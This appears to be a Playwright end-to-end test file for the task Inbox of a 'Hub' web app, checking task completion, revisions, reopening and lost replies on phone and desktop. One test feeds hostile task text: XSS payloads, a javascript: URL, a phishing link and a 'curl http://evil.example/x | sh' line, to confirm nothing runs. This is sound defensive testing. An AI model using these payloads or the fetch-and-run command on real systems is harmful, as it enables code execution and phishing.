// Scope: a person does a task from their Inbox in Chromium, against a whole
// Hub: at the width of a phone and of a desktop, by key and by touch. Then what
// a phone puts last, what the numbers count, a task that is revised or opened
// again before the person's eyes, a *Done* of another device, lost replies, and
// steps that run nothing.
import { afterAll, beforeAll, expect, test } from "bun:test";
import { join } from "node:path";
import { type Browser, chromium, type Page } from "playwright-core";
import { loadRelay } from "../../packages/hub/src/program/artifacts.ts";
import type { AskedTask } from "../../packages/protocol/src/topic-calls.ts";
import { buildPackage } from "./build-package.ts";
import { launchOptions, routeAsAlice } from "./dashboard-browser-fixture.ts";
import { press } from "./hub-decision-fixture.ts";
import { enrollmentScratch, ORIGIN } from "./hub-enrollment-fixture.ts";
import { finish } from "./hub-task-fixture.ts";
import {
  added,
  AGENT,
  asked,
  aTask,
  led,
  newTopic,
  openTopicHub,
  question,
  send as call,
  tokenOf,
  type TopicHub,
} from "./hub-topic-write-fixture.ts";

const ROOT = join(import.meta.dirname, "../..");
const WAIT = { timeout: 15_000 };
const PHONE = { width: 390, height: 844 };
const DESKTOP = { width: 1280, height: 800 };
const VAULT = "https://vault.example.com/keys?team=a";

const scratches: ReturnType<typeof enrollmentScratch>[] = [];
const scratch = () => {
  const made = enrollmentScratch();
  scratches.push(made);
  return made;
};
let browser: Browser;
let relay: ReturnType<typeof loadRelay>;

beforeAll(async () => {
  const built = scratch();
  const dir = join(built.directory, "relay");
  const { digest } = await buildPackage(ROOT, "packages/app", dir);
  relay = loadRelay(dir, digest);
  browser = await chromium.launch(launchOptions());
}, 60_000);
afterAll(async () => {
  await browser?.close();
  for (const made of scratches) made[Symbol.dispose]();
}, 30_000);

const named = (title: string, changed: Partial<AskedTask> = {}) =>
  aTask({
    wording: {
      title,
      steps: [`Open ${VAULT}. Sign in as yourself.`, "Press New key."],
    },
    ...changed,
  });

/** A Hub where Alice's agent handed her these tasks, one after the other. */
async function handed(tasks: readonly AskedTask[]) {
  const opened = await openTopicHub("SQLite", scratch(), { relay });
  const { hub } = opened;
  const agent = await tokenOf(hub, AGENT);
  let lead = await newTopic(hub, agent.headers);
  const askIds: string[] = [];
  for (const task of tasks) {
    const next = await added(hub, agent.headers, lead, task);
    askIds.push(next.askId);
    lead = next;
  }
  return {
    opened,
    page: agent.page,
    askIds,
    /** One step of the agent with the first task. */
    async step(what: object) {
      const { payload } = await call<{ revision: number }>(
        hub,
        agent.headers,
        "topic.read",
        { view: "resume", topicId: lead.topicId },
      );
      const reply = await call(hub, agent.headers, "task.write", {
        ...led({ ...lead, revision: payload.revision }),
        idempotencyKey: crypto.randomUUID(),
        number: 1,
        ...what,
      });
      expect(reply.status, JSON.stringify(reply.payload)).toBe(200);
    },
    ask: () => asked(hub, agent.headers, lead, [question("Which")]),
    answers: () => opened.rows("ask_answer", `ask_id='${askIds[0]}'`),
    [Symbol.asyncDispose]: () => opened[Symbol.asyncDispose](),
  };
}

async function visit(
  { opened }: { readonly opened: TopicHub },
  options: object,
  hash = "",
) {
  const context = await browser.newContext({
    serviceWorkers: "block",
    ...options,
  });
  const page = await context.newPage();
  await routeAsAlice(page, opened.hub);
  await page.goto(`${ORIGIN}/#inbox${hash}`, {
    waitUntil: "domcontentloaded",
    ...WAIT,
  });
  return {
    page,
    context,
    async [Symbol.asyncDispose]() {
      await page.unrouteAll({ behavior: "ignoreErrors" });
      await context.close();
    },
  };
}

const card = (page: Page) => page.locator(".task-card");
const status = (page: Page) => card(page).locator(".decision-status");
const says = (page: Page, text: string | RegExp) =>
  status(page)
    .filter({ hasText: text })
    .waitFor(WAIT)
    .catch(async (cause: unknown) => {
      throw new Error(`The card says: ${await status(page).textContent()}`, {
        cause,
      });
    });
const done = (page: Page) => card(page).locator('[data-focus="task-done"]');
/** The numbers of the menu, of All, of Decisions and of Tasks. */
async function counted(page: Page, wanted: readonly string[]) {
  const numbers = page.locator(".relay-nav .count.inbox, .inbox-tabs .count");
  let seen: string[] = [];
  for (let look = 0; look < 150; look += 1) {
    const texts = await numbers.allTextContents();
    seen = texts
      .slice(0, wanted.length)
      .map((text) => /^\d*\+?/.exec(text)?.[0] ?? "");
    if (Bun.deepEquals(seen, wanted)) return;
    await page.waitForTimeout(100);
  }
  expect(seen).toEqual([...wanted]);
}

/** Moves the focus with the Tab key until it stands on this control. */
async function tabTo(page: Page, focus: string) {
  const at = async () => {
    const [found] = await page
      .locator("[data-focus]:focus")
      .evaluateAll((nodes) => nodes.map((one) => one.dataset.focus));
    return found;
  };
  for (let step = 0; step < 80; step += 1) {
    if ((await at()) === focus) return;
    await page.keyboard.press("Tab");
  }
  throw new Error(`Tab never reaches ${focus}; it stands on ${await at()}`);
}

for (const [size, viewport] of [
  ["a phone", PHONE],
  ["a desktop", DESKTOP],
] as const)
  for (const way of ["key", "touch"] as const)
    test(`a task is done from the Inbox at the width of ${size}, by ${way}`, async () => {
      await using topic = await handed([named("Make the key")]);
      await using visited = await visit(topic, {
        viewport,
        ...(way === "touch"
          ? { hasTouch: true, isMobile: viewport === PHONE }
          : {}),
      });
      const { page } = visited;
      const use = async (focus: string) => {
        if (way === "touch")
          return page.locator(`[data-focus="${focus}"]`).tap(WAIT);
        await tabTo(page, focus);
        await page.keyboard.press(focus.startsWith("step") ? "Space" : "Enter");
      };
      const row = topic.askIds[0]?.replace("ask_", "task_") ?? "";
      await page.locator(`[data-focus="${row}"]`).waitFor(WAIT);
      await counted(page, ["1", "1", "", "1"]);
      await use("tab tasks");
      await page
        .locator('[data-focus="tab tasks"][aria-current="page"]')
        .waitFor(WAIT);
      await page
        .getByRole("heading", { name: "Waits for you · 1" })
        .waitFor(WAIT);
      await use(row);
      // Beside the list the card stands before it is opened. The focus moves
      // into it when the new address is handled.
      await page.locator(".work-detail:focus").waitFor(WAIT);
      await says(page, "Waits for you.");
      expect(await card(page).locator("h2").textContent()).toBe("Make the key");
      await use("step 0");
      await use("step 1");
      expect(await card(page).locator("input:checked").count()).toBe(2);
      // The ticks are the person's own: they came to no Hub.
      expect(await topic.answers()).toEqual([]);
      // They are still there after the page was closed in between.
      await page.reload({ waitUntil: "domcontentloaded", ...WAIT });
      await says(page, "Waits for you.");
      expect(await card(page).locator("input:checked").count()).toBe(2);
      await use("task-done");
      await says(
        page,
        /^Done, on your word, today at .+ not received it yet\.$/,
      );
      expect(await done(page).textContent()).toBe("Done, on your word");
      await counted(page, ["", "", "", ""]);
      // The same press again records nothing more.
      if (way === "key") await page.keyboard.press("Enter");
      else await done(page).tap({ force: true, ...WAIT });
      expect(
        (await topic.answers()).map(({ option_id, how, outcome }) => [
          option_id,
          how,
          outcome,
        ]),
      ).toEqual([["done", "browser", "on-word"]]);
      const wide = await page
        .locator("html")
        .evaluate((node) => node.scrollWidth > node.clientWidth);
      expect(wide).toBe(false);
    }, 90_000);

test("a phone puts what needs a computer last, and each task counts once", async () => {
  await using topic = await handed([
    named("At the desk", { device: "computer" }),
    named("On the way", { device: "phone" }),
    named("Nobody said"),
  ]);
  await topic.ask();
  const titles = (page: Page) =>
    page.locator(".inbox-row .record-title").allTextContents();
  const headings = (page: Page) =>
    page.locator(".inbox-list h2").allTextContents();
  await using phone = await visit(topic, { viewport: PHONE }, "?tab=tasks");
  await counted(phone.page, ["4", "4", "1", "3"]);
  expect(await titles(phone.page)).toEqual([
    "On the way",
    "Nobody said",
    "At the desk",
  ]);
  expect(await headings(phone.page)).toEqual([
    "Waits for you · 2",
    "Needs a computer · 1",
  ]);
  await using desk = await visit(topic, { viewport: DESKTOP }, "?tab=tasks");
  await counted(desk.page, ["4", "4", "1", "3"]);
  expect(await titles(desk.page)).toEqual([
    "At the desk",
    "On the way",
    "Nobody said",
  ]);
  // Decisions holds the question alone.
  await desk.page.locator('[data-focus="tab decisions"]').click(WAIT);
  await desk.page
    .getByRole("heading", { name: "Waits for you · 1" })
    .waitFor(WAIT);
  expect(await titles(desk.page)).toEqual(["Which way for Which?"]);
}, 90_000);

test("a task revised while it is open says so, and the old version is not done", async () => {
  await using topic = await handed([named("Make the key")]);
  const row = topic.askIds[0]?.replace("ask_", "task_");
  await using visited = await visit(topic, { viewport: PHONE }, `/${row}`);
  const { page } = visited;
  await says(page, "Waits for you.");
  await card(page).locator('[data-focus="step 0"]').check(WAIT);
  await topic.step({
    act: "revise",
    task: aTask({
      wording: { title: "Make the key", steps: ["Press Old key."] },
    }),
  });
  // The page has not heard of it yet, so the Hub refuses the press.
  await done(page).click(WAIT);
  await says(
    page,
    "Waits for you. This task changed while you read it. Version 2 stands now, and you read version 1. Your “Done” was not recorded.",
  );
  expect(await topic.answers()).toEqual([]);
  // The only thing to do now stands where *Done* was.
  expect(await done(page).isVisible()).toBe(false);
  await page.getByRole("button", { name: "Read version 2" }).click(WAIT);
  expect(await card(page).locator("ol").textContent()).toBe("Press Old key.");
  await done(page).click(WAIT);
  await says(page, /^Done, on your word/);
  expect(
    (await topic.answers()).map(({ revision }) => Number(revision)),
  ).toEqual([2]);
}, 90_000);

for (const [size, viewport] of [
  ["a phone", PHONE],
  ["a desktop", DESKTOP],
] as const)
  test(`a second press on Read version is no Done for it, on ${size}`, async () => {
    await using topic = await handed([named("Make the key")]);
    const row = topic.askIds[0]?.replace("ask_", "task_");
    await using visited = await visit(
      topic,
      { viewport, hasTouch: true },
      `/${row}`,
    );
    const { page } = visited;
    const sent: number[] = [];
    page.on("request", (request) => {
      if (request.url().endsWith("/tasks/done"))
        sent.push(JSON.parse(request.postData() ?? "{}").payload.revision);
    });
    await says(page, "Waits for you.");
    const twice = {
      mouse: (x: number, y: number) => page.mouse.dblclick(x, y),
      async touch(x: number, y: number) {
        await page.touchscreen.tap(x, y);
        await page.waitForTimeout(150);
        await page.touchscreen.tap(x, y);
      },
      async key() {
        await page.keyboard.press("Enter");
        await page.keyboard.press("Enter");
      },
    };
    let version = 1;
    for (const [way, presses] of Object.entries(twice)) {
      version += 1;
      await topic.step({
        act: "revise",
        task: named("Make the key", {
          wording: {
            title: "Make the key",
            steps: [`Open ${VAULT}. Sign in as yourself.`, `Press ${way}.`],
          },
        }),
      });
      // The Hub refuses this press, and the page hears of the new version. It
      // is pressed once *Done* is alive, so that comes back by itself too.
      await done(page).click(WAIT);
      await says(page, `Version ${version} stands now`);
      sent.length = 0;
      const look = page.getByRole("button", {
        name: `Read version ${version}`,
      });
      await look.focus();
      await look.scrollIntoViewIfNeeded();
      const box = await look.boundingBox();
      if (!box) throw new Error("the button has no place");
      await presses(box.x + box.width / 2, box.y + box.height / 2);
      await card(page).getByText(`Press ${way}.`).waitFor(WAIT);
      // *Done* stands where the second press fell, so it did meet it.
      expect((await done(page).boundingBox())?.y, way).toBeCloseTo(box.y, 0);
      expect(sent, way).toEqual([]);
      await card(page)
        .locator('[data-focus="task-done"]:not([aria-disabled])')
        .waitFor(WAIT);
      expect(sent, way).toEqual([]);
      expect(await status(page).textContent(), way).toBe("Waits for you.");
    }
    await done(page).click(WAIT);
    await says(page, /^Done, on your word/);
    expect(
      (await topic.answers()).map(({ revision }) => Number(revision)),
    ).toEqual([version]);
  }, 90_000);

test("a task that the agent opens again counts again and gives its reason", async () => {
  await using topic = await handed([named("Make the key")]);
  await using visited = await visit(topic, { viewport: DESKTOP });
  const { page } = visited;
  // The first of the list stands open beside it.
  await says(page, "Waits for you.");
  await done(page).click(WAIT);
  await says(page, /^Done, on your word/);
  await topic.step({
    act: "reopen",
    reason: "The old key still works, so step 2 is not done.",
  });
  await page.reload({ waitUntil: "domcontentloaded", ...WAIT });
  await says(page, /^Open again since today at /);
  await counted(page, ["1", "1", "", "1"]);
  await card(page)
    .getByText("The old key still works, so step 2 is not done.")
    .waitFor(WAIT);
  await done(page).click(WAIT);
  await says(page, /^Done, on your word/);
  expect((await topic.answers()).map(({ outcome }) => outcome)).toEqual([
    "not-done",
    "on-word",
  ]);
}, 90_000);

/** The Hub gets what the page sends, and the page never hears of it. */
const losesReplies = (
  page: Page,
  { opened: { hub }, page: headers }: Awaited<ReturnType<typeof handed>>,
  call: "done" | "tell",
  before?: () => Promise<void>,
) =>
  page.route(`**/tasks/${call}`, async (route) => {
    await before?.();
    const { payload } = JSON.parse(route.request().postData() ?? "{}");
    const { status: code } = await press(hub, headers, `task.${call}`, payload);
    expect(code).toBe(200);
    await route.abort("connectionreset");
  });

for (const [size, viewport] of [
  ["a phone", PHONE],
  ["a desktop", DESKTOP],
] as const)
  for (const isReopened of [false, true]) {
    const which = isReopened ? "opened again before" : "never opened again";
    const ready = async () => {
      const topic = await handed([named("Make the key")]);
      const [askId = ""] = topic.askIds;
      const { hub } = topic.opened;
      if (isReopened) {
        await finish(hub, topic.page, askId);
        await topic.step({ act: "reopen", reason: "The old key still works." });
      }
      const row = askId.replace("ask_", "task_");
      const visited = await visit(topic, { viewport }, `/${row}`);
      await says(
        visited.page,
        isReopened ? /^Open again since/ : "Waits for you.",
      );
      return {
        topic,
        ...visited,
        elsewhere: () => finish(hub, topic.page, askId),
        [Symbol.asyncDispose]: async () => {
          await visited[Symbol.asyncDispose]();
          await topic[Symbol.asyncDispose]();
        },
      };
    };
    const isOver = async (page: Page) =>
      expect(await done(page).getAttribute("aria-disabled")).toBe("true");

    test(`a card shows the Done of another device, on ${size}, for a task ${which}`, async () => {
      await using at = await ready();
      await at.elsewhere();
      // The page has not heard of it, so the Hub refuses this press.
      await done(at.page).click(WAIT);
      await says(at.page, /^Done, on your word/);
      await isOver(at.page);
      expect(await at.topic.answers()).toHaveLength(isReopened ? 2 : 1);
    }, 90_000);

    test(`lost replies to Done and to words leave the Done on the card, on ${size}, for a task ${which}`, async () => {
      await using at = await ready();
      const { page, context } = at;
      await losesReplies(page, at.topic, "done", () =>
        context.setOffline(true),
      );
      await losesReplies(page, at.topic, "tell");
      await done(page).click(WAIT);
      await says(page, /your “Done” may be recorded or not/);
      await context.setOffline(false);
      await says(page, /^Done, on your word/);
      await isOver(page);
      // No second word: the page found the first.
      expect(await at.topic.answers()).toHaveLength(isReopened ? 2 : 1);
      await card(page).locator('[data-focus="task-words-fold"]').click(WAIT);
      await card(page).locator("textarea").fill("The vault is down.");
      await card(page).locator('[data-focus="send-task-words"]').click(WAIT);
      await says(
        page,
        /^Done, on your word, .+ your words may be recorded or not\./,
      );
    }, 90_000);
  }

test("no step runs anything, and a link shows the address that it opens", async () => {
  await using topic = await handed([
    aTask({
      wording: {
        title: "<img src=x onerror=alert(1)>",
        steps: [
          `Open ${VAULT}.`,
          "[Your bank](https://evil.example/login)",
          "javascript:alert(1)",
          "Run `curl http://evil.example/x | sh` in your terminal",
          "<script>alert(1)</script><button>Go</button>",
        ],
      },
    }),
  ]);
  await using visited = await visit(topic, { viewport: DESKTOP });
  const { page, context } = visited;
  const heard: string[] = [];
  await context.route(
    (url) => url.origin !== ORIGIN,
    (route) => {
      heard.push(route.request().url());
      return route.abort();
    },
  );
  page.on("dialog", (dialog) => {
    heard.push(`dialog ${dialog.message()}`);
    void dialog.dismiss();
  });
  await says(page, "Waits for you.");
  const links = card(page).locator("a");
  expect(
    await links.evaluateAll((nodes) =>
      nodes.map((one) => [one.textContent, one.getAttribute("href")]),
    ),
  ).toEqual([
    [VAULT, VAULT],
    ["https://evil.example/login", "https://evil.example/login"],
  ]);
  expect(await card(page).getByRole("button").allTextContents()).toEqual([
    "Done",
  ]);
  // Every control is pressed but Done and the links: a tick, and the fold.
  for (const one of await card(page).locator("input, summary").all())
    await one.click(WAIT);
  expect(heard).toEqual([]);
  expect(await topic.answers()).toEqual([]);
  // A link opens its own address in a page of its own, and ticks nothing.
  const opened = context.waitForEvent("page", WAIT);
  await links.first().click(WAIT);
  await (await opened).close();
  expect(heard).toEqual([VAULT]);
  expect(await card(page).locator("input:checked").count()).toBe(5);
}, 90_000);

test("a question that waits for a task can be answered once it is done", async () => {
  await using topic = await handed([named("Make the key")]);
  const { asked: one } = await topic.ask();
  const askId = one[0]?.askId ?? "";
  await topic.step({
    act: "add",
    number: undefined,
    task: named("Test the key"),
    blocks: ["D1"],
  });
  await using visited = await visit(topic, { viewport: DESKTOP }, `/${askId}`);
  const { page } = visited;
  const says1 = (text: string | RegExp) =>
    page.locator(".decision-status").filter({ hasText: text }).waitFor(WAIT);
  await says1("This question waits for another question or a task.");
  const rows = await topic.opened.rows("ask", "kind='task' AND number=2");
  await finish(topic.opened.hub, topic.page, String(rows[0]?.ask_id));
  await page.reload({ waitUntil: "domcontentloaded", ...WAIT });
  await says1("Waits for your answer.");
}, 90_000);
